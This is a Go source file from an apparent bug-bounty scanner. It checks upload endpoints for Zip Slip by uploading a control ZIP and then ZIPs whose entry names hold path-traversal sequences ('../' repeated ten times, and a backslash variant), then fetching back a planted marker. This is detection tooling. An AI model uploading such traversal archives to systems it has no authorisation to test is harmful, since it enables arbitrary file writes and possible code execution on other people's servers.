// Zip Slip (Snyk's 2018 name for arbitrary file write via a path-
// traversal entry name inside a ZIP archive) is explicitly called out
// in this package's own top-level doc comment as a known gap ("It also
// skips ZIP/tar extraction symlink attacks -- would need the form to
// specifically be an archive-upload feature"). This file closes that
// gap with a generic (not product/CVE-specific) check: upload a ZIP
// whose single entry's name walks out of the intended extraction
// directory, and see whether the target's extraction logic honors it.
//
// This project has a standing rule, violated and walked back 11
// separate times before: every new vulnerability-detection pattern
// must avoid false positives BY DESIGN, not as an afterthought. Zip
// Slip has no equivalent of "the login form disappeared" or "the math
// expression evaluated" to confirm against, so this uses a two-tier,
// conservative confirmation instead of ever guessing from a status code
// or body-length difference alone:
//
//  1. A "control" ZIP (one ordinary, non-traversal entry) is uploaded
//     FIRST. If its entry's own content can't be independently located
//     and fetched back over HTTP (reusing this package's own
//     resolveUploadedFile -- the exact same machinery classifyStored
//     already relies on, fed the INNER entry's filename/marker rather
//     than the outer .zip's, since resolveUploadedFile only ever cares
//     what string to search for, not what produced the upload), this
//     endpoint's ZIP-extraction behavior (if any) can't be confirmed at
//     all, and there is no reliable way to test the attack attempt
//     either -- stop here with no finding rather than guess.
//  2. Only once the control proves this endpoint DOES extract ZIP
//     entries into individually-fetchable files does the attack ZIP (a
//     path-traversal entry name) get uploaded. Two possible outcomes,
//     reported at different confidence:
//     - Strong (Exploited: true, Critical): the traversal entry's own
//     planted marker is independently fetched back over HTTP via the
//     same resolveUploadedFile machinery -- proven arbitrary file
//     write outside the intended directory.
//     - Weaker (Exploited: false, High): the file's location can't be
//     independently confirmed, but the raw, unsanitized traversal
//     path string itself was echoed back verbatim in the upload
//     response (e.g. an "extracted files" manifest) -- real evidence
//     the archive was processed without rejecting the malicious entry
//     name, but not proof of where it landed. Mirrors this project's
//     existing graduated-confidence pattern (ssti.go's plain
//     "confirmed SSTI" finding vs rce_escalation.go's escalated
//     "confirmed RCE" finding: report exactly what's proven, nothing
//     more).
//
// If neither signal fires, TestZipSlip returns nil -- no "tried,
// nothing happened" row, matching this project's standing "only list
// when genuinely confirmed" rule (see nosqli.runOperatorPass's own doc
// comment for the identical reasoning applied to a different check).
package uploadtest

import (
	"archive/zip"
	"bytes"
	"context"
	"crypto/rand"
	"encoding/hex"
	"fmt"
	"net/http"
	"strings"

	"bbtool/internal/httpcheck"
)

// buildZipArchive returns a single-entry ZIP's raw bytes, with
// entryName as the (possibly path-traversal-laden) entry name.
func buildZipArchive(entryName string, content []byte) ([]byte, error) {
	var buf bytes.Buffer
	w := zip.NewWriter(&buf)
	f, err := w.Create(entryName)
	if err != nil {
		return nil, err
	}
	if _, err := f.Write(content); err != nil {
		return nil, err
	}
	if err := w.Close(); err != nil {
		return nil, err
	}
	return buf.Bytes(), nil
}

func zipSlipMarker() string {
	b := make([]byte, 6)
	_, _ = rand.Read(b)
	return hex.EncodeToString(b)
}

// zipSlipAttempt is one traversal entry name to try, paired with the
// absolute URL path a correct traversal SHOULD land it at -- when
// known in advance.
type zipSlipAttempt struct {
	entryName string
	// predictedPath, when non-empty, is the absolute path (from the
	// host's own root) this entry's content should land at if the
	// traversal is honored, checked via a direct fetch rather than
	// guessing from response text. Only meaningful for the forward-
	// slash variant: WE chose "tmp/" as its escape destination
	// ourselves, and Go's own net/url path resolution (mirroring what a
	// POSIX path-join does) clamps any number of leading "../" segments
	// at the root once they run out of directories to climb past -- 10
	// of them comfortably walks back past any realistically shallow
	// upload directory, landing exactly at predictedPath regardless of
	// where that upload directory actually is. The Windows-backslash
	// fallback's landing location depends entirely on the target's own
	// OS/language-specific path-joining behavior, which can't be
	// predicted from outside, so it has no predictedPath and relies on
	// the weaker raw-echo signal alone (see TestZipSlip's own loop).
	predictedPath string
}

// zipSlipTraversalAttempts returns the attempts tried, in order --
// forward-slash first (the overwhelmingly common real-world case: Go's
// own archive/zip, Java's java.util.zip, Python's zipfile and Node's
// adm-zip/unzipper all accept a "../"-laden entry name verbatim on a
// POSIX host), a Windows-backslash variant tried only as a fallback if
// the first confirms nothing -- mirrors this project's established
// "plain payload first, alternate-encoding variant only as a fallback"
// pattern (ssti's wafBypassPayloadFamilies, nosqli's form-then-JSON
// retry).
func zipSlipTraversalAttempts(marker string) []zipSlipAttempt {
	return []zipSlipAttempt{
		{
			entryName:     strings.Repeat("../", 10) + "tmp/bbtool-zipslip-" + marker + ".txt",
			predictedPath: "/tmp/bbtool-zipslip-" + marker + ".txt",
		},
		{
			entryName: strings.Repeat(`..\`, 10) + "bbtool-zipslip-" + marker + ".txt",
		},
	}
}

// TestZipSlip tries to upload a ZIP archive whose single entry's name
// is a path-traversal string, to see whether form's handler extracts it
// without sanitizing entry names first. See this file's own top-level
// doc comment for the full two-tier confirmation design and why it's
// shaped this way.
//
// seedDir mirrors Test's own parameter of the same name -- pass a
// previously-confirmed upload directory for this same form/host when
// the caller has one (e.g. from an earlier Test() call against the same
// form), "" otherwise.
func TestZipSlip(ctx context.Context, client *http.Client, form UploadForm, seedDir string, onAttempt func(string)) []Finding {
	before := snapshotPage(ctx, client, form.PageURL)
	if seedDir != "" && before.learnedDir != nil {
		*before.learnedDir = seedDir
		if before.learnedDirConfirmed != nil {
			*before.learnedDirConfirmed = true
		}
	}
	var hostRootBaseline httpcheck.Baseline
	if root, err := hostRootURL(form.PageURL); err == nil {
		hostRootBaseline = httpcheck.FetchBaseline(ctx, client, root)
	}
	pageIsStable := pageLooksStable(ctx, client, form.PageURL, before)

	controlMarker := zipSlipMarker()
	controlEntry := "bbtool-zipslip-control-" + controlMarker + ".txt"
	controlZipBytes, err := buildZipArchive(controlEntry, []byte("BBTOOL_ZIPSLIP_CONTROL_"+controlMarker))
	if err != nil {
		return nil
	}
	if ctx.Err() != nil {
		return nil
	}
	if onAttempt != nil {
		onAttempt("uploading a control ZIP (one ordinary, non-traversal entry) to " + form.ActionURL + " to confirm this endpoint actually extracts ZIP archives")
	}
	controlRes, cerr := submit(ctx, client, form, payload{
		category:    "Zip Slip control (non-traversal entry)",
		filename:    "bbtool-zipslip-control-" + controlMarker + ".zip",
		contentType: "application/zip",
		content:     controlZipBytes,
		marker:      controlMarker,
	})
	if cerr != nil {
		return nil
	}
	// resolveUploadedFile only cares what filename/marker to search
	// for, not what produced the upload -- feeding it the INNER entry's
	// own identity (not the outer .zip's) finds where extraction placed
	// it, reusing the exact same location-resolution machinery
	// classifyStored already relies on for a plain file upload.
	controlLoc := resolveUploadedFile(ctx, client, form, payload{filename: controlEntry, marker: controlMarker}, controlRes, before, hostRootBaseline, "", pageIsStable)
	if controlLoc == nil || !strings.Contains(controlLoc.body, controlMarker) {
		// Can't confirm this endpoint extracts ZIP entries into
		// individually-fetchable files at all -- no reliable way to test
		// the attack attempt either. See this file's own doc comment.
		return nil
	}

	root, rootErr := hostRootURL(form.PageURL)
	attackMarker := zipSlipMarker()
	attackContent := []byte("BBTOOL_ZIPSLIP_ATTACK_" + attackMarker)

	for _, attempt := range zipSlipTraversalAttempts(attackMarker) {
		if ctx.Err() != nil {
			return nil
		}
		entryName := attempt.entryName
		attackZipBytes, zerr := buildZipArchive(entryName, attackContent)
		if zerr != nil {
			continue
		}
		if onAttempt != nil {
			onAttempt(fmt.Sprintf("uploading a ZIP with a path-traversal entry name (%s) to %s", entryName, form.ActionURL))
		}
		attackRes, aerr := submit(ctx, client, form, payload{
			category:    "Zip Slip (path traversal in ZIP entry name)",
			filename:    "bbtool-zipslip-" + attackMarker + ".zip",
			contentType: "application/zip",
			content:     attackZipBytes,
			marker:      attackMarker,
		})
		if aerr != nil {
			continue
		}

		// Deterministic check first, when this attempt's traversal
		// targets a predictable absolute location (see zipSlipAttempt's
		// own doc comment) -- a direct fetch of the exact URL we
		// expect, rather than resolveUploadedFile's generic unknown-
		// location heuristics, which this self-chosen escape target
		// doesn't need and which can return an unrelated, merely-
		// fetchable-but-wrong candidate for a marker embedded mid-
		// filename (the marker alone, unlike the full filename, can
		// match inside a DIFFERENT real string that happens to contain
		// it as a substring up to that point, then stop short of the
		// rest of the real filename -- classify-style content checks
		// below still catch a wrong candidate as a harmless non-match,
		// exactly as locate.go's own doc comment describes, but trying
		// the one URL we can actually predict first avoids relying on
		// that fallback at all for this attempt).
		if attempt.predictedPath != "" && rootErr == nil {
			predictedURL := strings.TrimRight(root, "/") + attempt.predictedPath
			if status, _, body, _ := httpcheck.FetchPath(ctx, client, predictedURL); status >= 200 && status < 300 && strings.Contains(body, attackMarker) {
				return []Finding{{
					Title:    "Zip Slip: arbitrary file write via path traversal in ZIP entry name",
					Severity: SeverityCritical, Exploited: true,
					Description: fmt.Sprintf("Uploading a ZIP archive to %s whose single entry was named %q (a path-traversal "+
						"sequence) caused the extracted file's content to be independently located and fetched back at %s, "+
						"containing the marker planted in it (%s) -- the server extracted this entry OUTSIDE the directory it "+
						"uses for normal uploads (already proven by the control ZIP's own ordinary entry resolving correctly "+
						"there), without validating or sanitizing the entry's path first. Depending on where this traversal "+
						"can reach, this can overwrite application code, configuration, or scheduled-task/startup files for "+
						"full remote code execution.",
						form.ActionURL, entryName, predictedURL, attackMarker),
					Evidence:   fmt.Sprintf("Entry name %q extracted and independently fetched back at %s, containing the planted marker %s", entryName, predictedURL, attackMarker),
					URL:        predictedURL,
					RawRequest: attackRes.rawReq,
				}}
			}
		}

		// Fall back to the generic, unknown-location resolver -- covers
		// an endpoint whose own response (e.g. a redirect, or a link
		// naming the extracted file) reveals a DIFFERENT real landing
		// spot than the predicted one above (a shallower or deeper
		// upload directory than 10 "../" segments assumed, or the
		// backslash variant, which has no predictedPath at all).
		if loc := resolveUploadedFile(ctx, client, form, payload{filename: entryName, marker: attackMarker}, attackRes, before, hostRootBaseline, "", pageIsStable); loc != nil && strings.Contains(loc.body, attackMarker) {
			return []Finding{{
				Title:    "Zip Slip: arbitrary file write via path traversal in ZIP entry name",
				Severity: SeverityCritical, Exploited: true,
				Description: fmt.Sprintf("Uploading a ZIP archive to %s whose single entry was named %q (a path-traversal "+
					"sequence) caused the extracted file's content to be independently located and fetched back at %s, "+
					"containing the marker planted in it (%s) -- the server extracted this entry OUTSIDE the directory it "+
					"uses for normal uploads (already proven by the control ZIP's own ordinary entry resolving correctly "+
					"there), without validating or sanitizing the entry's path first. Depending on where this traversal "+
					"can reach, this can overwrite application code, configuration, or scheduled-task/startup files for "+
					"full remote code execution.",
					form.ActionURL, entryName, loc.url, attackMarker),
				Evidence:   fmt.Sprintf("Entry name %q extracted and independently fetched back at %s, containing the planted marker %s", entryName, loc.url, attackMarker),
				URL:        loc.url,
				RawRequest: attackRes.rawReq,
			}}
		}

		if strings.Contains(attackRes.body, entryName) {
			return []Finding{{
				Title:    "Possible Zip Slip: ZIP entry path traversal processed without apparent sanitization",
				Severity: SeverityHigh, Exploited: false,
				Description: fmt.Sprintf("Uploading a ZIP archive to %s whose single entry was named %q (a path-traversal "+
					"sequence) got a response that echoes this exact, unsanitized entry name back verbatim (e.g. in an "+
					"\"extracted files\" listing) -- real evidence the archive was accepted and the malicious entry name "+
					"was processed rather than rejected, but where the resulting file actually landed on disk could not "+
					"be independently confirmed over HTTP. Verify manually (e.g. via an out-of-band callback entry name, "+
					"or direct filesystem access) whether this is a real Zip Slip arbitrary file write.",
					form.ActionURL, entryName),
				Evidence:   fmt.Sprintf("Upload response for entry name %q echoed the raw, unsanitized path back verbatim", entryName),
				URL:        form.ActionURL,
				RawRequest: attackRes.rawReq,
			}}
		}
	}
	return nil
}
